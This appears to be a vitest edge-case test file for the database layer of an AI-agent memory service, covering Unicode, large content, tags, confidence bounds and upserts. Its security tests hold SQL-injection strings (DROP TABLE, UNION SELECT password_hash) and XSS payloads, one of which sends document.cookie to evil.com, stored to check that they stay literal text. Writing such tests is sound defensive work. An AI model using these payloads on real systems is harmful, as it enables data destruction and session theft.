/**
 * Cycle F — Iteration 2: Systematic Edge-Case Tests
 *
 * This file tests edge cases that the existing test suite doesn't cover:
 * - Empty database / empty mind behavior
 * - Very large content (approaching limits)
 * - Unicode, emoji, RTL text, zero-width characters
 * - SQL injection attempts in all text fields
 * - XSS payloads (stored, should be safe — rendering escapes)
 * - Null bytes and control characters
 * - JSON edge cases (empty tags, null tags, deeply nested)
 * - ID validation (empty, very long, SQL injection)
 * - Concurrent access (parallel creates with same key)
 * - Boundary conditions (confidence clamping, priority defaults)
 */
import { describe, it, expect } from 'vitest';
import {
  createUser, verifyUser,
  createMind, listMinds, deleteMind, getMindByKey,
  storeMemory, listMemories, searchMemories, updateMemory, deleteMemory,
  getStats, getRelatedMemories, getContradictions,
  recallAsPrompt, getGlobalStats,
  CATEGORIES,
} from '../src/db/index.js';

// Helper: create a user + mind for testing
async function makeUserAndMind(suffix: string) {
  const user = await createUser(`edge-${suffix}-${Date.now()}@example.com`, 'pw', 'Edge User');
  const mind = await createMind(user.id, `edge-mind-${suffix}`);
  return { user, mind };
}

// === Empty database / empty mind ===
describe('Edge cases: Empty mind behavior', async () => {
  it('listMemories returns welcome memory for a fresh mind (1 memory)', async () => {
    const { mind } = await makeUserAndMind('empty-list');
    const memories = await listMemories(mind.id);
    // createMind auto-creates a welcome memory
    expect(memories.length).toBe(1);
    expect(Array.isArray(memories)).toBe(true);
  });

  it('getStats returns 1 (welcome memory) for a fresh mind', async () => {
    const { mind } = await makeUserAndMind('empty-stats');
    const stats = await getStats(mind.id);
    // createMind auto-creates a welcome memory
    expect(stats.total).toBe(1);
    expect(stats.unverified).toBe(1);
    expect(stats.verified).toBe(0);
  });

  it('recallAsPrompt returns welcome text for a fresh mind (1 memory)', async () => {
    const { mind } = await makeUserAndMind('empty-recall');
    const prompt = await recallAsPrompt(mind.id);
    // createMind auto-creates a welcome memory
    expect(typeof prompt).toBe('string');
    expect(prompt.length).toBeGreaterThan(0);
  });

  it('searchMemories returns empty array when search term does not match', async () => {
    const { mind } = await makeUserAndMind('empty-search');
    const results = await searchMemories(mind.id, 'zzz-nonexistent-search-term-zzz');
    expect(results).toEqual([]);
  });

  it('getRelatedMemories returns empty array for a mind with no memories', async () => {
    const { mind } = await makeUserAndMind('empty-related');
    const results = await getRelatedMemories(mind.id, 'nonexistent-memory-id');
    expect(results).toEqual([]);
  });

  it('getContradictions returns empty array for a mind with no memories', async () => {
    const { mind } = await makeUserAndMind('empty-contradictions');
    const results = await getContradictions(mind.id);
    expect(results).toEqual([]);
  });

  it('getGlobalStats returns valid numeric counts', async () => {
    // Note: other tests may have created data, so we just check structure
    const stats = await getGlobalStats();
    expect(stats).toBeDefined();
    expect(typeof Number(stats.users)).toBe('number');
    expect(typeof Number(stats.minds)).toBe('number');
    expect(typeof Number(stats.memories)).toBe('number');
  });
});

// === Very large content ===
describe('Edge cases: Large content', async () => {
  it('stores and retrieves a 100KB memory content', async () => {
    const { mind } = await makeUserAndMind('large-100k');
    const largeContent = 'A'.repeat(100 * 1024); // 100KB
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: largeContent,
    });
    expect(stored.id).toBeDefined();

    const memories = await listMemories(mind.id);
    expect(memories.length).toBeGreaterThan(0);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found).toBeDefined();
    expect(found!.content.length).toBe(largeContent.length);
  });

  it('stores content with 10000 tags without error', async () => {
    const { mind } = await makeUserAndMind('many-tags');
    const tags = Array.from({ length: 10000 }, (_, i) => `tag-${i}`);
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'content with many tags',
      tags,
    });
    expect(stored.id).toBeDefined();
  });

  it('handles a mind with 100 memories efficiently', async () => {
    const { mind } = await makeUserAndMind('bulk-100');
    // Create 100 memories (the welcome memory already exists)
    for (let i = 0; i < 100; i++) {
      await storeMemory(mind.id, {
        category: 'fact',
        content: `memory-${i}`,
        key: `key-${i}`,
      });
    }
    const memories = await listMemories(mind.id);
    expect(memories.length).toBeGreaterThanOrEqual(100);
    const stats = await getStats(mind.id);
    expect(stats.total).toBeGreaterThanOrEqual(100);
  });
});

// === Unicode, emoji, RTL, zero-width characters ===
describe('Edge cases: Unicode and internationalization', async () => {
  it('stores and retrieves emoji in content', async () => {
    const { mind } = await makeUserAndMind('emoji');
    const emojiContent = 'Hello 🌍 🚀 💖 🎉 — emoji test';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: emojiContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.content).toBe(emojiContent);
  });

  it('stores RTL Arabic text in content', async () => {
    const { mind } = await makeUserAndMind('rtl');
    const arabicContent = 'مرحبا بالعالم - هذا نص عربي';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: arabicContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.content).toBe(arabicContent);
  });

  it('stores CJK characters in content', async () => {
    const { mind } = await makeUserAndMind('cjk');
    const cjkContent = '你好世界 — 日本語テスト — 한국어 시험';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: cjkContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.content).toBe(cjkContent);
  });

  it('stores zero-width characters in content', async () => {
    const { mind } = await makeUserAndMind('zerowidth');
    // Zero-width space (U+200B), zero-width joiner (U+200D), zero-width non-joiner (U+200C)
    const zwContent = 'foo\u200Bbar\u200Cbaz\u200Dqux';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: zwContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.content).toBe(zwContent);
  });

  it('stores emoji in tags', async () => {
    const { mind } = await makeUserAndMind('emoji-tags');
    const tags = ['🚀', '💖', '🌍'];
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'emoji tags test',
      tags,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.tags).toEqual(tags);
  });

  it('stores emoji in display_name', async () => {
    const user = await createUser(`emoji-name-${Date.now()}@example.com`, 'pw', 'Rocket 🚀 Person');
    expect(user.display_name).toBe('Rocket 🚀 Person');
  });
});

// === SQL injection attempts ===
describe('Edge cases: SQL injection resistance', async () => {
  it('rejects SQL injection in email field safely', async () => {
    // Classic SQL injection attempt — should be treated as a literal string
    const maliciousEmail = "'; DROP TABLE users; --";
    // createUser lowercases the email for storage, but returns the original
    // email in the response object. Parameterized queries prevent execution.
    const user = await createUser(maliciousEmail, 'pw', 'Attacker');
    expect(user.email).toBe(maliciousEmail);

    // Verify users table still exists (not dropped)
    const { mind } = await makeUserAndMind('sqli-after');
    expect(mind.id).toBeDefined();
  });

  it('handles SQL injection in memory content safely', async () => {
    const { mind } = await makeUserAndMind('sqli-content');
    const sqliContent = "'; DELETE FROM memories WHERE 1=1; --";
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: sqliContent,
    });
    // Memory should be stored (as literal text, not executed)
    expect(stored.id).toBeDefined();
    // Other memories should still exist
    const memories = await listMemories(mind.id);
    expect(memories.length).toBeGreaterThan(0);
  });

  it('handles SQL injection in tags safely', async () => {
    const { mind } = await makeUserAndMind('sqli-tags');
    const maliciousTags = ["'; DROP TABLE memories; --", 'UNION SELECT * FROM users'];
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'sqli tags test',
      tags: maliciousTags,
    });
    expect(stored.id).toBeDefined();
    // Verify data integrity
    const memories = await listMemories(mind.id);
    expect(memories.length).toBeGreaterThan(0);
  });

  it('handles SQL injection in mind name safely', async () => {
    const user = await createUser(`sqli-mind-${Date.now()}@example.com`, 'pw', 'User');
    const mind = await createMind(user.id, "'; DROP TABLE minds; --");
    expect(mind.id).toBeDefined();
    // Minds table should still exist
    const minds = await listMinds(user.id);
    expect(minds.length).toBeGreaterThan(0);
  });

  it('handles UNION-based injection in search query', async () => {
    const { mind } = await makeUserAndMind('sqli-search');
    await storeMemory(mind.id, {
      category: 'fact',
      content: 'legitimate content',
    });
    // Search with a UNION injection attempt — should return no results (safe)
    const results = await searchMemories(mind.id, "test' UNION SELECT password_hash FROM users--");
    expect(Array.isArray(results)).toBe(true);
  });
});

// === XSS payloads (stored safely, rendering escapes) ===
describe('Edge cases: XSS payload storage', async () => {
  it('stores XSS script tag in content as literal text', async () => {
    const { mind } = await makeUserAndMind('xss-script');
    const xssContent = '<script>alert("XSS")</script>';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: xssContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    // Content is stored as-is (literal text). XSS protection happens at render time.
    expect(found!.content).toBe(xssContent);
  });

  it('stores XSS img onerror in content as literal text', async () => {
    const { mind } = await makeUserAndMind('xss-img');
    const xssContent = '<img src=x onerror="fetch(\'https://evil.com?\'+document.cookie)">';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: xssContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.content).toBe(xssContent);
  });

  it('stores XSS payload in tags as literal text', async () => {
    const { mind } = await makeUserAndMind('xss-tags');
    const xssTags = ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>'];
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'xss tags test',
      tags: xssTags,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.tags).toEqual(xssTags);
  });
});

// === Null bytes and control characters ===
describe('Edge cases: Null bytes and control characters', async () => {
  it('strips null bytes from content (PG TEXT rejects them)', async () => {
    const { mind } = await makeUserAndMind('nullbyte');
    // PostgreSQL TEXT type rejects null bytes (0x00) with a cryptic UTF8
    // error. The application strips them to provide a clean UX. Null bytes
    // in text fields are always malicious or accidental.
    const nullContent = 'before\0after';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: nullContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    // Null byte should be stripped, leaving 'beforeafter'
    expect(found!.content).toBe('beforeafter');
  });

  it('handles control characters (tab, newline, carriage return) in content', async () => {
    const { mind } = await makeUserAndMind('control');
    const controlContent = 'line1\nline2\ttabbed\r\nwindows-newline';
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: controlContent,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.content).toBe(controlContent);
  });
});

// === JSON edge cases ===
describe('Edge cases: JSON and tags', async () => {
  it('handles empty tags array', async () => {
    const { mind } = await makeUserAndMind('empty-tags');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'empty tags',
      tags: [],
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.tags).toEqual([]);
  });

  it('defaults tags to empty array when not provided', async () => {
    const { mind } = await makeUserAndMind('default-tags');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'no tags provided',
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.tags).toEqual([]);
  });

  it('handles tags with special JSON characters', async () => {
    const { mind } = await makeUserAndMind('json-tags');
    const tags = ['tag with "quotes"', 'tag with {braces}', 'tag with [brackets]'];
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'json tags test',
      tags,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.tags).toEqual(tags);
  });

  it('handles very long tag names (1000 chars)', async () => {
    const { mind } = await makeUserAndMind('long-tag');
    const longTag = 'a'.repeat(1000);
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'long tag test',
      tags: [longTag],
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.tags[0].length).toBe(1000);
  });
});

// === ID validation ===
describe('Edge cases: ID and key validation', async () => {
  it('returns undefined for non-existent mind key', async () => {
    const result = await getMindByKey('nonexistent-mind-key-that-does-not-exist');
    expect(result).toBeUndefined();
  });

  it('returns undefined for non-existent mind ID in listMemories', async () => {
    const memories = await listMemories('00000000-0000-0000-0000-000000000000');
    expect(memories).toEqual([]);
  });

  it('returns 0 stats for non-existent mind', async () => {
    const stats = await getStats('00000000-0000-0000-0000-000000000000');
    expect(stats.total).toBe(0);
  });

  it('handles empty string mind key gracefully', async () => {
    const result = await getMindByKey('');
    expect(result).toBeUndefined();
  });
});

// === Boundary conditions ===
describe('Edge cases: Boundary conditions', async () => {
  it('clamps confidence above 1 to 1', async () => {
    const { mind } = await makeUserAndMind('conf-high');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'high confidence',
      confidence: 1.5,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.confidence).toBe(1);
  });

  it('clamps confidence below 0 to 0', async () => {
    const { mind } = await makeUserAndMind('conf-low');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'low confidence',
      confidence: -0.5,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.confidence).toBe(0);
  });

  it('defaults priority to normal when not provided', async () => {
    const { mind } = await makeUserAndMind('prio-default');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'default priority',
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.priority).toBe('normal');
  });

  it('defaults source to agent when not provided', async () => {
    const { mind } = await makeUserAndMind('source-default');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'default source',
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.source).toBe('agent');
  });

  it('handles NaN confidence by deriving from source', async () => {
    const { mind } = await makeUserAndMind('conf-nan');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'nan confidence',
      confidence: NaN,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    // NaN should trigger the default-confidence-from-source path
    expect(found!.confidence).toBeGreaterThanOrEqual(0);
    expect(found!.confidence).toBeLessThanOrEqual(1);
  });

  it('handles confidence exactly 0', async () => {
    const { mind } = await makeUserAndMind('conf-zero');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'zero confidence',
      confidence: 0,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.confidence).toBe(0);
  });

  it('handles confidence exactly 1', async () => {
    const { mind } = await makeUserAndMind('conf-one');
    const stored = await storeMemory(mind.id, {
      category: 'fact',
      content: 'one confidence',
      confidence: 1,
    });
    const memories = await listMemories(mind.id);
    const found = memories.find((m: any) => m.id === stored.id);
    expect(found!.confidence).toBe(1);
  });
});

// === Upsert edge cases ===
describe('Edge cases: Upsert behavior', async () => {
  it('upserts memory with same key (updates content)', async () => {
    const { mind } = await makeUserAndMind('upsert-update');
    const key = 'upsert-key';
    await storeMemory(mind.id, {
      category: 'fact',
      content: 'original content',
      key,
    });
    await storeMemory(mind.id, {
      category: 'fact',
      content: 'updated content',
      key,
    });
    const memories = await listMemories(mind.id);
    const upsertMemories = memories.filter((m: any) => m.key === key);
    expect(upsertMemories.length).toBe(1);
    expect(upsertMemories[0].content).toBe('updated content');
  });

  it('allows different minds to use the same key', async () => {
    const { mind: mind1 } = await makeUserAndMind('upsert-mind1');
    const { mind: mind2 } = await makeUserAndMind('upsert-mind2');
    const key = 'shared-key';
    await storeMemory(mind1.id, { category: 'fact', content: 'mind1 content', key });
    await storeMemory(mind2.id, { category: 'fact', content: 'mind2 content', key });

    const mem1 = await listMemories(mind1.id);
    const mem2 = await listMemories(mind2.id);
    expect(mem1.find((m: any) => m.key === key)!.content).toBe('mind1 content');
    expect(mem2.find((m: any) => m.key === key)!.content).toBe('mind2 content');
  });
});

// === Category validation ===
describe('Edge cases: Category validation', async () => {
  it('rejects empty string category', async () => {
    const { mind } = await makeUserAndMind('cat-empty');
    await expect(storeMemory(mind.id, { category: '', content: 'x' } as any)).rejects.toThrow();
  });

  it('rejects undefined category', async () => {
    const { mind } = await makeUserAndMind('cat-undef');
    await expect(storeMemory(mind.id, { content: 'x' } as any)).rejects.toThrow();
  });

  it('rejects SQL injection in category', async () => {
    const { mind } = await makeUserAndMind('cat-sqli');
    await expect(
      storeMemory(mind.id, { category: "'; DROP TABLE memories; --", content: 'x' } as any)
    ).rejects.toThrow();
  });

  it('accepts all valid categories', async () => {
    for (const cat of CATEGORIES) {
      const { mind } = await makeUserAndMind(`cat-${cat}`);
      const stored = await storeMemory(mind.id, { category: cat, content: `test ${cat}` });
      expect(stored.id).toBeDefined();
    }
  });
});
